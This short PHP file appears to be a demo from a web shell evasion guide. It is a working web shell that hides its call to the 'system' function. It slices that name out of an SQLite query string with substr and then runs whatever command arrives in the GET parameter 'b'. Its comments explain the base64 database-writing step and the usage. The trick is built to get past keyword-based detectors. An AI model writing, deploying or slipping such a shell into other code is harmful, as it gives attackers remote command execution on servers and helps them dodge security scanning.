<?php
// Demo for Guide 11.2 Reading Database | 手册 11.2 读取数据库
// 前置步骤：先用 file_put_contents 写入一个 Sqlite 数据库文件（test表中name字段含"system"）
// $datatest = "[文件的base64编码]";
// file_put_contents('./AabyssZG.db', base64_decode($datatest));
// 然后通过PDO读取数据库内容提取高危函数
// 用法 Usage: GET b=<command>
$path = "AabyssZG.db";

$db = new PDO("sqlite:" . $path);

// 连接数据库后查询敏感关键词
$sql_stmt = $db->prepare('select * from test where name="system"');
$sql_stmt->execute();

// 提取敏感关键词并进行拼接
$f = substr($sql_stmt->queryString, -7, 6);
$f($_GET['b']);       // system($_GET['b']);
